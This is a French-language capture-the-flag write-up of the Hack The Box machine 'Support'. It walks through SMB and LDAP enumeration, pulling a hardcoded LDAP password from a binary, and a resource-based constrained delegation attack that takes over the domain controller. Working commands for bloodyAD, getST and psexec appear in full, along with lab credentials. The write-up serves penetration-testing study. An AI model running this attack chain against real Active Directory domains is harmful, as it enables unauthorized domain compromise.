Contexte: La machine « support » est un poste Windows doté d'un partage SMB autorisant l'authentification anonyme. Après connexion à ce partage, un fichier exécutable est découvert. Ce fichier interroge le serveur LDAP de la machine afin d'identifier les utilisateurs disponibles. Par rétro-ingénierie, analyse réseau ou émulation, le mot de passe utilisé par le binaire pour se connecter au serveur LDAP est identifié et peut être utilisé pour effectuer d'autres requêtes LDAP. Un utilisateur nommé « support » est identifié dans la liste des utilisateurs, et son champ d'information contient son mot de passe, permettant ainsi une connexion WinRM à la machine. Une fois connecté, les informations de domaine peuvent être collectées via SharpHound, et BloodHound révèle que le groupe « Comptes de support partagés », auquel appartient l'utilisateur « support », dispose des privilèges GenericAll sur le contrôleur de domaine. Une attaque par délégation contrainte basée sur les ressources est alors menée, et un shell en tant que NT Authority\System est obtenu.

### Nmap output

```powershell
Nmap scan report for 10.129.230.181
Host is up (0.34s latency).
Not shown: 65516 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-05-30 17:41:27Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: support.htb0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: support.htb0., Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49676/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49688/tcp open  msrpc         Microsoft Windows RPC
49693/tcp open  msrpc         Microsoft Windows RPC
49714/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-05-30T17:42:22
|_  start_date: N/A
|_clock-skew: -15s
| smb2-security-mode: 
|   311: 
|_    Message signing enabled and required

NSE: Script Post-scanning.
Initiating NSE at 18:43
Completed NSE at 18:43, 0.00s elapsed
Initiating NSE at 18:43
Completed NSE at 18:43, 0.00s elapsed
Initiating NSE at 18:43
Completed NSE at 18:43, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 312.62 seconds
           Raw packets sent: 196693 (8.654MB) | Rcvd: 144 (6.336KB)

```

DC: DC

Domain:support.htb

- 88: Kerberos
- 389:ldap
- 445:smb
- 3269/3268: Possible d’énumération du catalogue global de l’AD

![](images/image-95.png)

![](images/image-96.png)

- Presque tous les fichiers de ce partage sont des outils publics, mais l'un d'eux ne l'est pas: c’est le UserInfo.exe.zip. On le télécharge et on l’extrait
- Cherchons les mot de passe codés en dur utilisé pour LDAP dans le fichier binaire UserInfo.exe ?
	- Vérifions la nature de l’exécutable
![](images/image-97.png)
	- UserInfo.exe est un binaire **PE32 Windows** mais compilé en **.NET/Mono assembly, **ce qui confirme qu'il peut être exécuté et analysé directement avec mono(outil qui permet d’exécuter des app .NET sur linux sans modification du code sources)
![](images/image-98.png)
    On voit que c’est un programme pour retrouver des utilisateurs avec deux commandes : find et user qui se connectent probablement avec LDAP en arrière plan
	- Testons l’une des commandes
![](images/image-99.png)
    une option est requise. Mais avant cela ouvrons notre wireshark avant de lancer la commande pour voir ce qui se passe 
![](images/image-100.png)
![](images/image-101.png)
![](images/image-102.png)
    En analysant le 4ème paquet on voit donc le mot de passe d’authentification
	- Enunération ldap avec le compte support et le passwd 
```powershell
ldapsearch -LLL -H ldap://$target -D "support\\ldap" -w 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' -b 'DC=support,DC=htb' "(objectClass=user)" sAMAccountName description
```
![](images/image-103.png)
![](images/image-104.png)
	- Ces différents users sont mis dans un fichier pour tester un password spraying
	- Recherche poussée avec 
```powershell
ldapsearch -H ldap://$target -D "support\\ldap" -w 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' -b 'DC=support,DC=htb' "(objectClass=user)" > ldapsaech.txt
# Ou avec ldapdomaindump
ldapdomaindump -u "support\\ldap" -p 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' $target
#Le mot de passe se trouve dans le champ info
```
    Dans le fichier on tombe sur
```powershell
# support, Users, support.htb
dn: CN=support,CN=Users,DC=support,DC=htb
objectClass: top
objectClass: person
objectClass: organizationalPerson
objectClass: user
cn: support
c: US
l: Chapel Hill
st: NC
postalCode: 27514
distinguishedName: CN=support,CN=Users,DC=support,DC=htb
instanceType: 4
whenCreated: 20220528111200.0Z
whenChanged: 20220528111201.0Z
uSNCreated: 12617
info: Ironside47pleasure40Watchful
memberOf: CN=Shared Support Accounts,CN=Users,DC=support,DC=htb
memberOf: CN=Remote Management Users,CN=Builtin,DC=support,DC=htb
uSNChanged: 12630
company: support
streetAddress: Skipper Bowles Dr
name: support
objectGUID:: CqM5MfoxMEWepIBTs5an8Q==
userAccountControl: 66048
badPwdCount: 1
codePage: 0
countryCode: 0
badPasswordTime: 134246908181649651
lastLogoff: 0
lastLogon: 0
pwdLastSet: 132982099209777070
primaryGroupID: 513
objectSid:: AQUAAAAAAAUVAAAAG9v9Y4G6g8nmcEILUQQAAA==
accountExpires: 9223372036854775807
logonCount: 0
sAMAccountName: support
sAMAccountType: 805306368
objectCategory: CN=Person,CN=Schema,CN=Configuration,DC=support,DC=htb
dSCorePropagationData: 20220528111201.0Z
dSCorePropagationData: 16010101000000.0Z
```
	- Le mot de passe de support qui se trouve dans la session info: Ironside47pleasure40Watchful
	- On tente une connexion winrm vu que le port 5985 est ouvert sur la machine
![](images/image-105.png)
	- Connexion réussie maintenant passons à l’énumération des privilège de l’user
![](images/image-106.png)
	- On voit que cet user a le privilède d’ajout dans un domain. ALors avec bloodhound, trouvons dans les serivices 
```powershell
bloodhound-python -u support -p 'Ironside47pleasure40Watchful' -d support.htb -dc DC.support.htb -ns $target -c All --zip
```
![](images/image-107.png)

Ces données seront uploader pour voir dans quel groupe ajouter

![](images/image-108.png)

On voit que Le groupe **Shared Support Accounts** a **GenericAll** sur **DC.SUPPORT.HTB** , contrôle total sur le Domain Controller. C'est l'attaque **RBCD (Resource-Based Constrained Delegation)**
![](images/image-109.png)
    Par défaut sa valeur est **10** — tout utilisateur authentifié peut créer jusqu'à 10 comptes machine dans le domaine. C'est ce qui rend l'attaque RBCD possible sans privilèges élevés.
```powershell
bloodyAD --host $target -d support.htb -u support -p 'Ironside47pleasure40Watchful' add computer FAKPC 'Password123!'
```
![](images/image-110.png)
```powershell
bloodyAD --host $target -d support.htb -u support -p 'Ironside47pleasure40Watchful' add rbcd 'DC$' 'FAKPC$'
```
![](images/image-111.png)
```powershell
getST -spn 'cifs/DC.support.htb' -impersonate Administrator -dc-ip $target 'support.htb/FAKPC$:Password123!'
```
![](images/image-112.png)
```powershell
export KRB5CCNAME=Administrator@cifs_DC.support.htb@SUPPORT.HTB.ccache

impacket-psexec -k -no-pass DC.support.htb
```
![](images/image-113.png)
    Infiltration reussie. Nous sommes connecté en tant que Admin….. 
![](images/image-114.png)

### Avec Rebeus lire le blog suivant

[Abuse Resource-Based Constrained Delegation to Gain Unauthorized Access](https://medium.com/r3d-buck3t/how-to-abuse-resource-based-constrained-delegation-to-gain-unauthorized-access-36ac8337dd5a)

Réalisé par Mathurin AMADOU alias Nosh